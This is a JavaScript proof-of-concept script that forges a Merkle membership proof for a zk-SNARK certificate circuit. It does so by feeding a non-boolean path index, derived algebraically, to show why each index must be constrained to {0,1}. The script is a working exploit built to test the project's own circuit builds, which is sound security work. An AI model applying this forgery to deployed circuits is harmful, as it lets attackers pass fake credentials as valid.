/**
 * demo_pathindices_forgery.js
 *
 * Demonstrates why every Merkle path index must be constrained to {0,1}.
 *
 * In the first circuit version (5,201 constraints) pathIndices[i] was only used
 * in the swap  sl = idx * (sibling - node),  left = node + sl,  right = sibling - sl.
 * For a non-boolean idx the pair (left, right) is any pair on the line
 * left + right = node + sibling, so a prover can plug an arbitrary leaf into a
 * path that was built for a different certificate and still reach the same root.
 *
 * Attack (needs only ONE honest (left,right) pair of the target tree, i.e. the
 * published leaf/sibling pair of any certificate under that root):
 *   honest level-0 pair: (L, R) = (leaf_honest, sibling0)
 *   forged leaf        : f = Poseidon(forgedCertID, attrs', secret')   (any f)
 *   choose sibling'    : s = L + R - f
 *   choose index       : k = (L - f) / (L + R - 2f)   (mod p)   -> k is not 0 or 1
 *   then left = f + k(s - f) = L and right = s - k(s - f) = R, so level 0 hashes to
 *   the honest parent and the remaining (honest) levels reach the honest root.
 *
 * Usage:
 *   BUILD_DIR=circuits/build node scripts/demo_pathindices_forgery.js
 * BUILD_DIR must contain certificate_verifier_js/, zkey_final.zkey and vk.json.
 * Output: results/pathindices_forgery_<label>.json  (label = LABEL env, default "current")
 */
"use strict";
const snarkjs = require("snarkjs");
const { buildPoseidon } = require("circomlibjs");
const { execFileSync } = require("child_process");
const path = require("path");
const fs = require("fs");
const os = require("os");

const P = 21888242871839275222246405745257275088548364400416034343698204186575808495617n;
const BUILD = path.resolve(process.env.BUILD_DIR || path.join(__dirname, "../circuits/build"));
const LABEL = process.env.LABEL || "current";
const WASM = path.join(BUILD, "certificate_verifier_js/certificate_verifier.wasm");
const GEN = path.join(BUILD, "certificate_verifier_js/generate_witness.js");
const ZKEY = path.join(BUILD, "zkey_final.zkey");
const VK = JSON.parse(fs.readFileSync(path.join(BUILD, "vk.json"), "utf8"));

const mod = (x) => ((x % P) + P) % P;
function inv(a) { let [r0, r1, s0, s1] = [P, mod(a), 0n, 1n];
  while (r1 !== 0n) { const q = r0 / r1; [r0, r1] = [r1, r0 - q * r1]; [s0, s1] = [s1, s0 - q * s1]; }
  return mod(s0); }

(async () => {
  const poseidon = await buildPoseidon();
  const H = (xs) => poseidon.F.toObject(poseidon(xs));

  // honest certificate (certID 111) and its (degenerate PoC) path: siblings 0, indices 0
  const secret = 0xDEADBEEFn, attrs = [1n, 2n, 3n, 4n, 5n];
  const leafHonest = H([111n, ...attrs, secret]);
  let root = leafHonest;
  for (let i = 0; i < 20; i++) root = H([root, 0n]);

  // forged certificate: different certID, different attributes, different secret
  const forgedID = 999n, forgedAttrs = [7n, 7n, 7n, 7n, 7n], forgedSecret = 12345n;
  const f = H([forgedID, ...forgedAttrs, forgedSecret]);
  const L = leafHonest, R = 0n;
  const s = mod(L + R - f);
  const k = mod((L - f) * inv(L + R - 2n * f));

  const pathElements = ["0", ...Array(19).fill("0")]; pathElements[0] = s.toString();
  const pathIndices = Array(20).fill("0"); pathIndices[0] = k.toString();
  const input = {
    certID: forgedID.toString(), attributes: forgedAttrs.map(String), issuerSecret: forgedSecret.toString(),
    merkleRoot: root.toString(), pathElements, pathIndices,
  };

  const res = { label: LABEL, circuitBuild: path.relative(process.cwd(), BUILD),
    forgedCertID: input.certID, merkleRoot: input.merkleRoot,
    nonBooleanIndex: k.toString(), witnessGenerated: false, proofVerifies: null, error: null };

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "forge-"));
  const inP = path.join(tmp, "input.json"), wP = path.join(tmp, "w.wtns");
  fs.writeFileSync(inP, JSON.stringify(input));
  try {
    execFileSync(process.execPath, [GEN, WASM, inP, wP], { stdio: "pipe" });
    res.witnessGenerated = true;
    // reuse one single-thread curve so groth16.verify does not start a worker thread per CPU core
    globalThis.curve_bn128 = await snarkjs.curves.getCurveFromName("bn128", { singleThread: true });
    const { proof, publicSignals } = await snarkjs.groth16.prove(ZKEY, wP, null, { singleThread: true });
    res.publicSignals = publicSignals;
    res.proofVerifies = await snarkjs.groth16.verify(VK, publicSignals, proof);
  } catch (e) {
    res.error = String(e.stderr || e.message).split("\n").filter(Boolean).slice(0, 3).join(" | ").slice(0, 300);
  }
  fs.rmSync(tmp, { recursive: true, force: true });
  fs.mkdirSync(path.join(__dirname, "../results"), { recursive: true });
  const out = path.join(__dirname, "../results", `pathindices_forgery_${LABEL}.json`);
  fs.writeFileSync(out, JSON.stringify(res, null, 2));
  console.log(JSON.stringify(res, null, 2));
  process.exit(0);
})();
